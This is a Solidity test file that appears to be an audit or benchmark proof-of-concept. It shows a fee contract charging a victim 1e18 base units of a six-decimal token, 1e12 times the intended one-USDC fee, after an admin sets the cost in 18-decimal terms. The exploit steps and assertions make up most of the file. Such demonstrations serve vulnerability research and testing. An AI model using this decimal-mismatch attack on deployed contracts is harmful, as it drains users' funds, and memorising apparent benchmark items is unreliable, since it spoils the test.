// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract SixDecimalsToken_9113_L03_r3 is MockERC20 {
    function decimals() public pure returns (uint8) {
        return 6;
    }
}

contract Exploit_9113_L03_r3 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xB0B);
        SixDecimalsToken_9113_L03_r3 token = new SixDecimalsToken_9113_L03_r3();

        _victim(victim);
        _attacker(victim);
        _protocol(address(blueprint));
        _measureToken(address(token));

        _impact("token_decimals", 18);
        _impact("token_decimals_actual", 6);
        _impact("cond_admin_action", 1);
        _impact("cond_victim_extra_approval", 1);
        _impact("intended_fee_amount", 1e6);
        _impact("victim_loss_amount", 1e18);
        _impact("overcharge_factor", 1e12);

        _setup(token);

        token.mint(victim, 1e18);
        vm.prank(victim);
        token.approve(address(blueprint), 1e18);

        (bytes32 projectId, bytes32 requestID) = _create(victim, address(token));

        vm.prank(address(0xBEEF));
        blueprint.submitDeploymentRequest(projectId, requestID);

        uint256 beforeBal = token.balanceOf(victim);
        uint256 feeBefore = token.balanceOf(blueprint.feeCollectionWalletAddress());
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfig(address(token), projectId, requestID, "updated");
        uint256 afterBal = token.balanceOf(victim);
        uint256 feeAfter = token.balanceOf(blueprint.feeCollectionWalletAddress());

        uint256 charged = beforeBal - afterBal;
        uint256 intended = 1e6; // 1 USDC (6 decimals)

        // The contract charges 1e18 base units (1e12 USDC) instead of the intended 1 USDC.
        assertEq(charged, 1e18, "victim overcharged 1e18 base units");
        assertEq(charged / intended, 1e12, "overcharge factor is 1e12x");
        assertEq(feeAfter - feeBefore, 1e18, "fee wallet received 1e18 base units");
    }

    function _setup(SixDecimalsToken_9113_L03_r3 token) private {
        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(token), 1e18);
    }

    function _create(address victim, address token) private returns (bytes32 projectId, bytes32 requestID) {
        projectId = keccak256(abi.encodePacked("proj", victim));
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(projectId, "proposal", address(0), "server", token);
    }
}

